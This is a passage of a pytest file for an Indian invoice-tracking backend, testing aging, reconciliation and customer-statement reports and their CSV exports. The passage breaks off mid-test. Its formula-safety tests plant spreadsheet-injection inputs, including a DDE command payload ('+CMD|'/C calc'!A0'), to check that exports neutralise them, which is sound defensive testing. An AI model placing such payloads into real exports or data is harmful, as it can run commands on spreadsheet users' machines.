"""FR-14 Backend Reports Tests: Aging, Reconciliation, Customer Statements.

Run from ``backend/`` with ``DATABASE_URL`` pointing at the disposable
PostgreSQL database on port 55432:

    python -m pytest test_fr14_reports.py -v

Tests cover:
- Aging report JSON & CSV (live and customer-filtered)
- Reconciliation report JSON & CSV
- Customer statement JSON & CSV
- RBAC: WORKSPACE_READ for JSON, REPORTS_EXPORT for CSV
- Workspace isolation
- Cutoff accuracy: receipt allocated later, reversed allocation, refund/chargeback cutoffs
- CSV formula safety and exact paise formatting
- Opening balance + ledger movements = closing balance = customer aging
- Frozen snapshot payload preservation
"""

import csv
import io
import os
import uuid
from datetime import date, datetime, timedelta, timezone
from decimal import Decimal

import pytest
from sqlalchemy import create_engine, func, select, text
from sqlalchemy.engine import make_url
from sqlalchemy.orm import Session, sessionmaker

from app.core.config import settings
from app.core.permissions import Permission
from app.domain.reports import (
    build_aging_export_csv,
    build_aging_report,
    build_customer_statement,
    build_customer_statement_export_csv,
    build_reconciliation_export_csv,
    build_reconciliation_report,
    format_minor_inr,
    render_csv_bytes,
    sanitize_csv_text,
)
from app.models import (
    BankAccount,
    BankTransaction,
    Chargeback,
    ChargebackDebit,
    CreditNote,
    Customer,
    ImportBatch,
    Invoice,
    Membership,
    PaymentAllocation,
    Payout,
    PayoutItem,
    Receipt,
    Refund,
    ReconciliationMatch,
    SandboxPayment,
    User,
    Workspace,
)
from app.models.base import TimestampMixin, UUIDPrimaryKeyMixin

# ──────────────────────────────────────────────────────────────────────
# DB session fixture (disposable DB only, port 55432)
# ──────────────────────────────────────────────────────────────────────

EXPECTED_DB_NAME = "invoice_tracker"
EXPECTED_DB_USER = "invoice_app"
EXPECTED_DB_PORT = 55432
EXPECTED_DB_REVISION = "t46a1b2c3d4e"  # FR-14 baseline


def _verified_db_url() -> str:
    raw_url = os.environ.get("DATABASE_URL") or settings.database_url
    if not raw_url:
        raise RuntimeError("DATABASE_URL is required (disposable test DB on port 55432).")
    try:
        parsed = make_url(raw_url)
    except Exception as exc:
        raise RuntimeError("Invalid DATABASE_URL format.") from exc
    safe_url = parsed.render_as_string(hide_password=True)
    if (
        parsed.database != EXPECTED_DB_NAME
        or parsed.username != EXPECTED_DB_USER
        or parsed.port != EXPECTED_DB_PORT
    ):
        raise RuntimeError(
            f"Refusing to run against unexpected DB target: {safe_url!r} "
            f"(expected {EXPECTED_DB_NAME} / {EXPECTED_DB_USER} / port {EXPECTED_DB_PORT})."
        )
    return raw_url


@pytest.fixture(scope="function")
def db_session() -> Session:
    """Get a DB session after fail-closed identity and revision checks."""
    raw_url = _verified_db_url()
    safe_url = make_url(raw_url).render_as_string(hide_password=True)
    engine = create_engine(
        raw_url,
        pool_pre_ping=True,
        connect_args={"connect_timeout": 5},
    )
    factory = sessionmaker(bind=engine, autoflush=False, autocommit=False)
    session = factory()
    try:
        db_name, db_user, db_port = session.execute(
            text("SELECT current_database(), current_user, inet_server_port()")
        ).fetchone()
        assert (db_name, db_user, db_port) == (
            EXPECTED_DB_NAME,
            EXPECTED_DB_USER,
            EXPECTED_DB_PORT,
        ), f"Unexpected live DB identity {(db_name, db_user, db_port)!r} for {safe_url!r}"
        revs = [
            row[0]
            for row in session.execute(
                text("SELECT version_num FROM alembic_version")
            ).fetchall()
        ]
        assert revs == [EXPECTED_DB_REVISION], (
            f"Expected Alembic revision [{EXPECTED_DB_REVISION}], got {revs!r}"
        )
        yield session
    finally:
        session.rollback()
        session.close()
        engine.dispose()


# ──────────────────────────────────────────────────────────────────────
# Workspace & data fixtures
# ──────────────────────────────────────────────────────────────────────

@pytest.fixture(scope="function")
def workspace_and_customer(db_session):
    """Create a workspace with a customer. Return (workspace, customer)."""
    ws = Workspace(
        id=uuid.uuid4(),
        name=f"FR14 Test Workspace {uuid.uuid4()}",
        base_currency="INR",
        timezone="Asia/Kolkata",
    )
    db_session.add(ws)
    db_session.flush()

    cust = Customer(
        id=uuid.uuid4(),
        workspace_id=ws.id,
        name="Test Customer",
        email=f"test-{uuid.uuid4()}@example.com",
        gstin="24ABCDE1234F1Z5",
    )
    db_session.add(cust)
    db_session.flush()
    db_session.commit()
    return ws, cust


@pytest.fixture(scope="function")
def second_workspace_and_customer(db_session):
    """Create a second workspace for isolation tests."""
    ws = Workspace(
        id=uuid.uuid4(),
        name=f"FR14 Test Workspace 2 {uuid.uuid4()}",
        base_currency="INR",
        timezone="Asia/Kolkata",
    )
    db_session.add(ws)
    db_session.flush()

    cust = Customer(
        id=uuid.uuid4(),
        workspace_id=ws.id,
        name="Test Customer 2",
        email=f"test2-{uuid.uuid4()}@example.com",
    )
    db_session.add(cust)
    db_session.flush()
    db_session.commit()
    return ws, cust


def _create_workspace_user(
    db_session: Session, workspace: Workspace, label: str = "fixture"
) -> User:
    """Create a valid workspace member for actor/uploader foreign keys."""
    suffix = uuid.uuid4().hex
    user = User(
        id=uuid.uuid4(),
        email=f"fr14-{label}-{suffix}@example.com",
        full_name=f"FR14 {label}",
        password_hash="not-used-by-fixture",
        is_active=True,
    )
    db_session.add(user)
    db_session.flush()
    db_session.add(
        Membership(
            id=uuid.uuid4(),
            workspace_id=workspace.id,
            user_id=user.id,
            role="owner",
            status="active",
            can_export=True,
        )
    )
    db_session.flush()
    return user


def _create_import_batch(
    db_session: Session, workspace: Workspace
) -> tuple[ImportBatch, BankAccount]:
    """Create a committed statement batch with the current required fields."""
    uploader = _create_workspace_user(db_session, workspace, "uploader")
    account = BankAccount(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        account_name="FR14 Test Account",
        bank_name="Test Bank",
        masked_account_no="XXXX4242",
        currency_code=workspace.base_currency,
    )
    db_session.add(account)
    db_session.flush()
    batch = ImportBatch(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        bank_account_id=account.id,
        uploaded_by=uploader.id,
        filename="fr14-statement.csv",
        file_sha256=uuid.uuid4().hex * 2,
        storage_key=f"s3://fr14/{uuid.uuid4().hex}.csv",
        status="committed",
    )
    db_session.add(batch)
    db_session.flush()
    return batch, account


def _create_bank_transaction(
    db_session: Session,
    *,
    workspace: Workspace,
    batch: ImportBatch,
    account: BankAccount,
    txn_date: date,
    amount_minor: int,
    reconciliation_status: str = "unmatched",
    duplicate_review_status: str = "none",
    external_txn_ref: str | None = None,
    raw_description: str = "Test credit",
) -> BankTransaction:
    """Create a bank statement line using the current non-null fields."""
    txn = BankTransaction(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        import_batch_id=batch.id,
        bank_account_id=account.id,
        txn_date=txn_date,
        direction="credit",
        amount_minor=amount_minor,
        external_txn_ref=external_txn_ref,
        raw_description=raw_description,
        normalized_description=raw_description.strip(),
        dedup_fingerprint=uuid.uuid4().hex * 2,
        duplicate_review_status=duplicate_review_status,
        reconciliation_status=reconciliation_status,
    )
    db_session.add(txn)
    db_session.flush()
    return txn


def _create_invoice(db_session, workspace, customer, issue_date, due_date, total_minor, invoice_number=None, is_opening=False, effective_date=None):
    """Helper to create an issued invoice."""
    inv = Invoice(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        customer_id=customer.id,
        invoice_number=invoice_number or f"INV-{uuid.uuid4().hex[:8]}",
        financial_year="2025-26",
        lifecycle_status="issued",
        payment_status="unpaid",
        issue_date=issue_date,
        due_date=due_date,
        currency_code="INR",
        subtotal_minor=total_minor,
        tax_total_minor=0,
        total_minor=total_minor,
        is_opening_balance=is_opening,
        opening_balance_effective_date=effective_date,
    )
    db_session.add(inv)
    db_session.flush()
    return inv


def _create_receipt(db_session, workspace, customer, receipt_date, amount_minor, source_type="manual", reference=None):
    """Helper to create a confirmed receipt."""
    rcpt = Receipt(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        customer_id=customer.id,
        source_type=source_type,
        receipt_date=receipt_date,
        currency_code="INR",
        amount_minor=amount_minor,
        reference=reference,
        status="confirmed",
    )
    db_session.add(rcpt)
    db_session.flush()
    return rcpt


def _create_allocation(db_session, workspace, receipt, invoice, amount_minor, allocated_at=None, status="active", reversed_at=None):
    """Helper to create a payment allocation."""
    alloc = PaymentAllocation(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        receipt_id=receipt.id,
        invoice_id=invoice.id,
        amount_minor=amount_minor,
        allocated_at=allocated_at or datetime.utcnow(),
        status=status,
        reversed_at=reversed_at,
    )
    db_session.add(alloc)
    db_session.flush()
    return alloc


def _create_credit_note(db_session, workspace, invoice, issue_date, amount_minor, reason="Credit"):
    """Helper to create an issued credit note."""
    cn = CreditNote(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        invoice_id=invoice.id,
        credit_note_number=f"CN-{uuid.uuid4().hex[:8]}",
        issue_date=issue_date,
        amount_minor=amount_minor,
        reason=reason,
        status="issued",
    )
    db_session.add(cn)
    db_session.flush()
    return cn


def _allocation_for_receipt_invoice(
    db_session: Session, workspace: Workspace, receipt: Receipt, invoice: Invoice
) -> PaymentAllocation:
    """Return the allocation used by sandbox refund/chargeback fixtures."""
    allocation = db_session.scalars(
        select(PaymentAllocation)
        .where(
            PaymentAllocation.workspace_id == workspace.id,
            PaymentAllocation.receipt_id == receipt.id,
            PaymentAllocation.invoice_id == invoice.id,
        )
        .order_by(PaymentAllocation.allocated_at.asc(), PaymentAllocation.id.asc())
    ).first()
    assert allocation is not None, "Sandbox refund/chargeback fixtures require an allocation"
    return allocation


def _create_or_get_sandbox_payment(
    db_session: Session, workspace: Workspace, invoice: Invoice
) -> SandboxPayment:
    """Create/reuse the same-workspace sandbox capture parent for a fixture."""
    payment = db_session.scalars(
        select(SandboxPayment)
        .where(
            SandboxPayment.workspace_id == workspace.id,
            SandboxPayment.invoice_id == invoice.id,
        )
        .order_by(SandboxPayment.created_at.asc(), SandboxPayment.id.asc())
    ).first()
    if payment is None:
        payment = SandboxPayment(
            id=uuid.uuid4(),
            workspace_id=workspace.id,
            invoice_id=invoice.id,
            amount_minor=int(invoice.total_minor),
            currency_code=invoice.currency_code,
            status="succeeded",
        )
        db_session.add(payment)
        db_session.flush()
    return payment


def _create_chargeback_debit(db_session, workspace, invoice, receipt, effective_date, amount_minor, chargeback_id=None):
    """Create a lost chargeback and its immutable debit with valid parents."""
    allocation = _allocation_for_receipt_invoice(
        db_session, workspace, receipt, invoice
    )
    payment = _create_or_get_sandbox_payment(db_session, workspace, invoice)
    cb_id = chargeback_id or uuid.uuid4()
    effective_at = datetime(
        effective_date.year,
        effective_date.month,
        effective_date.day,
        tzinfo=timezone.utc,
    )
    chargeback = Chargeback(
        id=cb_id,
        workspace_id=workspace.id,
        provider="sandbox",
        provider_chargeback_id=f"cb-{uuid.uuid4().hex}",
        sandbox_payment_id=payment.id,
        receipt_id=receipt.id,
        payment_allocation_id=allocation.id,
        invoice_id=invoice.id,
        amount_minor=amount_minor,
        currency_code=invoice.currency_code,
        status="lost",
        opened_at=effective_at,
        resolved_at=effective_at,
    )
    db_session.add(chargeback)
    db_session.flush()
    debit = ChargebackDebit(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        chargeback_id=chargeback.id,
        sandbox_payment_id=payment.id,
        receipt_id=receipt.id,
        payment_allocation_id=allocation.id,
        invoice_id=invoice.id,
        amount_minor=amount_minor,
        currency_code=invoice.currency_code,
        effective_date=effective_date,
    )
    db_session.add(debit)
    db_session.flush()
    return debit


def _create_refund(db_session, workspace, invoice, receipt, refund_date, amount_minor):
    """Create a processed refund with valid same-workspace parents."""
    allocation = _allocation_for_receipt_invoice(
        db_session, workspace, receipt, invoice
    )
    payment = _create_or_get_sandbox_payment(db_session, workspace, invoice)
    processed_at = datetime(
        refund_date.year,
        refund_date.month,
        refund_date.day,
        tzinfo=timezone.utc,
    )
    ref = Refund(
        id=uuid.uuid4(),
        workspace_id=workspace.id,
        provider="sandbox",
        provider_refund_id=f"refund-{uuid.uuid4().hex[:8]}",
        sandbox_payment_id=payment.id,
        receipt_id=receipt.id,
        payment_allocation_id=allocation.id,
        invoice_id=invoice.id,
        amount_minor=amount_minor,
        currency_code=invoice.currency_code,
        refund_date=refund_date,
        reason="Test refund",
        status="processed",
        opened_at=processed_at,
        processed_at=processed_at,
    )
    db_session.add(ref)
    db_session.flush()
    return ref


# ──────────────────────────────────────────────────────────────────────
# Test Classes
# ──────────────────────────────────────────────────────────────────────

class TestFR14AgingReport:
    """Tests for aging report (JSON & CSV)."""

    def test_aging_report_basic(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        # Create invoices with different due dates
        inv1 = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)  # 31 days overdue
        inv2 = _create_invoice(db_session, ws, cust, date(2026, 5, 20), date(2026, 6, 5), 300000)   # 10 days overdue
        inv3 = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 20), 200000)   # not overdue
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        assert report["workspace_id"] == str(ws.id)
        assert report["as_of"] == "2026-06-15"
        assert report["currency_code"] == "INR"
        assert report["total_outstanding_minor"] == 1000000  # 500k + 300k + 200k
        assert report["buckets"]["days_31_60"] == 500000
        assert report["buckets"]["days_1_30"] == 300000
        assert report["buckets"]["current"] == 200000
        assert len(report["items"]) == 3

    def test_aging_report_with_credit_note(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        _create_credit_note(db_session, ws, inv, date(2026, 5, 20), 200000, "Partial credit")
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        # Outstanding = 500000 - 200000 = 300000
        assert report["total_outstanding_minor"] == 300000
        assert report["items"][0]["credit_notes_applied_minor"] == 200000
        assert report["items"][0]["outstanding_minor"] == 300000

    def test_aging_report_with_allocation(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 5, 20), 300000)
        _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 5, 20))
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        # Outstanding = 500000 - 300000 = 200000
        assert report["total_outstanding_minor"] == 200000
        assert report["items"][0]["outstanding_minor"] == 200000

    def test_aging_report_reversed_allocation(self, db_session, workspace_and_customer):
        """Test reversed allocation is excluded after reversal date."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 5, 20), 300000)
        # Allocation reversed on 2026-06-01 (before as_of_date)
        _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 5, 20), status="reversed", reversed_at=datetime(2026, 6, 1))
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        # Reversed before cutoff, so allocation excluded, outstanding = 500000
        assert report["total_outstanding_minor"] == 500000
        assert report["items"][0]["outstanding_minor"] == 500000

    def test_aging_report_reversed_allocation_after_cutoff(self, db_session, workspace_and_customer):
        """Test reversed allocation still counts if reversed after as_of_date."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 5, 20), 300000)
        # Allocation reversed on 2026-06-20 (after as_of_date)
        _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 5, 20), status="reversed", reversed_at=datetime(2026, 6, 20))
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        # Reversed after cutoff, so allocation still counts, outstanding = 200000
        assert report["total_outstanding_minor"] == 200000
        assert report["items"][0]["outstanding_minor"] == 200000

    def test_aging_report_with_chargeback_debit(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 5, 20), 500000)
        _create_allocation(
            db_session,
            ws,
            rcpt,
            inv,
            500000,
            allocated_at=datetime(2026, 6, 1),
        )
        # Lost chargeback adds back to outstanding
        _create_chargeback_debit(db_session, ws, inv, rcpt, date(2026, 6, 1), 200000)
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        # Outstanding = 500000 - 500000 + 200000 = 200000
        assert report["total_outstanding_minor"] == 200000

    def test_aging_report_with_refund(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 5, 20), 500000)
        _create_allocation(
            db_session,
            ws,
            rcpt,
            inv,
            500000,
            allocated_at=datetime(2026, 6, 1),
        )
        # Processed refund adds back to outstanding
        _create_refund(db_session, ws, inv, rcpt, date(2026, 6, 1), 200000)
        db_session.commit()

        report = build_aging_report(db_session, workspace=ws, as_of_date=today)

        # Outstanding = 500000 - 500000 + 200000 = 200000
        assert report["total_outstanding_minor"] == 200000

    def test_aging_report_customer_filter(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        inv1 = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        # Create second customer in same workspace
        cust2 = Customer(id=uuid.uuid4(), workspace_id=ws.id, name="Customer 2", email=f"c2-{uuid.uuid4()}@example.com")
        db_session.add(cust2)
        db_session.flush()
        inv2 = _create_invoice(db_session, ws, cust2, date(2026, 5, 1), date(2026, 5, 15), 300000)
        db_session.commit()

        report_all = build_aging_report(db_session, workspace=ws, as_of_date=today)
        report_cust = build_aging_report(db_session, workspace=ws, as_of_date=today, customer_id=cust.id)

        assert report_all["total_outstanding_minor"] == 800000
        assert report_cust["total_outstanding_minor"] == 500000
        assert len(report_cust["items"]) == 1
        assert report_cust["items"][0]["customer_id"] == str(cust.id)

    def test_aging_report_opening_balance(self, db_session, workspace_and_customer):
        """Opening balance invoice visible only from effective_date."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        # Opening balance effective 2026-06-01
        inv_ob = _create_invoice(
            db_session, ws, cust, date(2025, 1, 1), date(2025, 1, 15), 100000,
            is_opening=True, effective_date=date(2026, 6, 1)
        )
        # Regular invoice
        inv_reg = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        db_session.commit()

        # Before effective date
        report_before = build_aging_report(db_session, workspace=ws, as_of_date=date(2026, 5, 31))
        # After effective date
        report_after = build_aging_report(db_session, workspace=ws, as_of_date=today)

        assert report_before["total_outstanding_minor"] == 500000  # Only regular
        assert report_after["total_outstanding_minor"] == 600000   # Both

    def test_aging_export_csv_formula_safety(self, db_session, workspace_and_customer):
        """CSV export neutralizes formula injection."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        # Invoice number starting with = (formula)
        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000, invoice_number="=SUM(A1:A2)")
        # Customer name with formula prefix
        cust.name = "+CMD|'/C calc'!A0"
        db_session.commit()

        report, csv_bytes = build_aging_export_csv(db_session, workspace=ws, as_of_date=today)

        csv_text = csv_bytes.decode("utf-8")
        # Formula prefixes should be prefixed with '
        assert "'=SUM(A1:A2)" in csv_text
        assert "'+CMD|'/C calc'!A0" in csv_text
        # No bare formula prefixes
        assert "\n=SUM" not in csv_text
        assert "\n+CMD" not in csv_text

    def test_aging_export_csv_paise_formatting(self, db_session, workspace_and_customer):
        """CSV uses exact 2-decimal paise formatting without float."""
        ws, cust = workspace_and_customer
        today = date(2026, 6, 15)

        # Amounts that test paise formatting
        _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 123456)  # 1234.56
        _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 100)      # 1.00
        _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 5)        # 0.05
        db_session.commit()

        report, csv_bytes = build_aging_export_csv(db_session, workspace=ws, as_of_date=today)

        csv_text = csv_bytes.decode("utf-8")
        # Check exact formatting
        assert "1234.56" in csv_text
        assert "1.00" in csv_text
        assert "0.05" in csv_text
        # Minor columns should be exact integers
        assert "123456" in csv_text
        assert "100" in csv_text
        assert "5" in csv_text


class TestFR14ReconciliationReport:
    """Tests for reconciliation report (JSON & CSV)."""

    def test_reconciliation_report_basic(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        # Invoiced in period
        inv = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 500000)
        # Cash collected
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 10), 300000)
        _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 6, 10))
        db_session.commit()

        report = build_reconciliation_report(db_session, workspace=ws, from_date=from_date, to_date=to_date)

        assert report["workspace_id"] == str(ws.id)
        assert report["from_date"] == "2026-06-01"
        assert report["to_date"] == "2026-06-30"
        assert report["collection"]["invoiced_minor"] == 500000
        assert report["collection"]["cash_collected_minor"] == 300000
        assert report["collection"]["net_applied_minor"] == 300000

    def test_reconciliation_report_unmatched_bank_credits(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        # Create a current committed statement batch and bank account.
        batch, account = _create_import_batch(db_session, ws)

        # Bank credit not matched
        _create_bank_transaction(
            db_session,
            workspace=ws,
            batch=batch,
            account=account,
            txn_date=date(2026, 6, 15),
            amount_minor=500000,
        )
        db_session.commit()

        report = build_reconciliation_report(db_session, workspace=ws, from_date=from_date, to_date=to_date)

        assert len(report["unmatched_bank_credits"]) == 1
        assert report["unmatched_bank_credits"][0]["remaining_minor"] == 500000

    def test_reconciliation_report_chargeback_cutoff(self, db_session, workspace_and_customer):
        """Chargeback debits before/after to_date cutoff."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 10), 500000)
        _create_allocation(
            db_session,
            ws,
            rcpt,
            inv,
            500000,
            allocated_at=datetime(2026, 6, 1),
        )
        # Chargeback effective during period
        _create_chargeback_debit(db_session, ws, inv, rcpt, date(2026, 6, 20), 200000)
        # Chargeback effective after period (should not appear in period metrics)
        _create_chargeback_debit(db_session, ws, inv, rcpt, date(2026, 7, 5), 100000)
        db_session.commit()

        report = build_reconciliation_report(db_session, workspace=ws, from_date=from_date, to_date=to_date)

        # Period chargeback debits
        assert report["collection"]["chargeback_debits_minor"] == 200000
        # Only the debit effective by the cutoff is pending at that cutoff.
        assert report["reconciliation"]["pending_chargeback_debits_at_cutoff_minor"] == 200000

    def test_reconciliation_report_refund_cutoff(self, db_session, workspace_and_customer):
        """Refunds before/after to_date cutoff."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 10), 500000)
        _create_allocation(
            db_session,
            ws,
            rcpt,
            inv,
            500000,
            allocated_at=datetime(2026, 6, 1),
        )
        # Refund during period
        _create_refund(db_session, ws, inv, rcpt, date(2026, 6, 20), 200000)
        # Refund after period
        _create_refund(db_session, ws, inv, rcpt, date(2026, 7, 5), 100000)
        db_session.commit()

        report = build_reconciliation_report(db_session, workspace=ws, from_date=from_date, to_date=to_date)

        assert report["collection"]["refund_debits_minor"] == 200000
        # The July refund is not effective at the June cutoff.
        assert report["reconciliation"]["pending_refunds_at_cutoff_minor"] == 200000

    def test_reconciliation_export_csv_formula_safety(self, db_session, workspace_and_customer):
        """Reconciliation CSV neutralizes formula injection."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        # Reconciliation exports contain unmatched statement records, not an
        # invoice listing. Put the formula in a field that is actually exported.
        batch, account = _create_import_batch(db_session, ws)
        _create_bank_transaction(
            db_session,
            workspace=ws,
            batch=batch,
            account=account,
            txn_date=date(2026, 6, 15),
            amount_minor=500000,
            external_txn_ref="UTR-FORMULA",
            raw_description="=1+1",
        )
        db_session.commit()

        report, csv_bytes = build_reconciliation_export_csv(db_session, workspace=ws, from_date=from_date, to_date=to_date)

        csv_text = csv_bytes.decode("utf-8")
        assert "'=1+1" in csv_text
        assert "\n=1+1" not in csv_text

    def test_reconciliation_export_csv_paise_formatting(self, db_session, workspace_and_customer):
        """Reconciliation CSV uses exact paise formatting."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        _create_invoice(db_session, ws, cust, date(2026, 6, 1), date(2026, 6, 15), 123456)
        db_session.commit()

        report, csv_bytes = build_reconciliation_export_csv(db_session, workspace=ws, from_date=from_date, to_date=to_date)

        csv_text = csv_bytes.decode("utf-8")
        assert "1234.56" in csv_text
        assert "123456" in csv_text


class TestFR14CustomerStatement:
    """Tests for customer statement (JSON & CSV)."""

    def test_customer_statement_basic(self, db_session, workspace_and_customer):
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        # Opening balance (invoice before period)
        inv_open = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        # Invoice issued in period
        inv_new = _create_invoice(db_session, ws, cust, date(2026, 6, 10), date(2026, 6, 25), 300000)
        # Payment in period
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 15), 400000)
        _create_allocation(db_session, ws, rcpt, inv_open, 300000, allocated_at=datetime(2026, 6, 15))
        _create_allocation(db_session, ws, rcpt, inv_new, 100000, allocated_at=datetime(2026, 6, 15))
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        assert stmt["workspace_id"] == str(ws.id)
        assert stmt["customer_id"] == str(cust.id)
        assert stmt["from_date"] == "2026-06-01"
        assert stmt["to_date"] == "2026-06-30"
        # Opening balance = 500000
        assert stmt["summary"]["opening_balance_minor"] == 500000
        # Invoiced in period = 300000
        assert stmt["summary"]["invoiced_minor"] == 300000
        # Payments applied = 400000
        assert stmt["summary"]["payments_applied_minor"] == 400000
        # Closing balance = 500000 + 300000 - 400000 = 400000
        assert stmt["summary"]["closing_balance_minor"] == 400000
        assert stmt["summary"]["ledger_closing_balance_minor"] == 400000
        assert stmt["summary"]["aging_closing_balance_minor"] == 400000

    def test_customer_statement_balances_match(self, db_session, workspace_and_customer):
        """Opening + movements = closing = aging closing."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv1 = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 100000)
        inv2 = _create_invoice(db_session, ws, cust, date(2026, 6, 5), date(2026, 6, 20), 200000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 10), 150000)
        _create_allocation(db_session, ws, rcpt, inv1, 100000, allocated_at=datetime(2026, 6, 10))
        _create_allocation(db_session, ws, rcpt, inv2, 50000, allocated_at=datetime(2026, 6, 10))
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        # Verify balance equation
        opening = stmt["summary"]["opening_balance_minor"]
        movements_sum = sum(m["receivable_delta_minor"] for m in stmt["receivable_movements"])
        closing = stmt["summary"]["closing_balance_minor"]
        aging_closing = stmt["summary"]["aging_closing_balance_minor"]
        ledger_closing = stmt["summary"]["ledger_closing_balance_minor"]

        assert opening + movements_sum == closing
        assert closing == aging_closing
        assert closing == ledger_closing

    def test_customer_statement_receipt_allocated_later(self, db_session, workspace_and_customer):
        """Receipt received in period but allocated after period."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        # Receipt in period
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 15), 300000)
        # Allocation AFTER period (2026-07-05)
        _create_allocation(db_session, ws, rcpt, inv, 300000, allocated_at=datetime(2026, 7, 5))
        db_session.commit()

        stmt = build_customer_statement(db_session, workspace=ws, customer=cust, from_date=from_date, to_date=to_date)

        # Receipt shows in receipts collected
        assert stmt["receipts_summary"]["receipts_collected_in_period_minor"] == 300000
        # But no payment applied in receivable movements (allocation after cutoff)
        payments_in_movements = sum(
            m["receivable_delta_minor"] for m in stmt["receivable_movements"]
            if m["entry_type"] == "payment_applied"
        )
        assert payments_in_movements == 0
        # Unapplied funds at closing
        assert stmt["receipts_summary"]["unapplied_closing_minor"] == 300000
        # Closing balance still includes full invoice (not reduced)
        assert stmt["summary"]["closing_balance_minor"] == 500000

    def test_customer_statement_reversed_allocation(self, db_session, workspace_and_customer):
        """Reversed allocation shows as separate entry with positive delta."""
        ws, cust = workspace_and_customer
        from_date = date(2026, 6, 1)
        to_date = date(2026, 6, 30)

        inv = _create_invoice(db_session, ws, cust, date(2026, 5, 1), date(2026, 5, 15), 500000)
        rcpt = _create_receipt(db_session, ws, cust, date(2026, 6, 1), 300000)
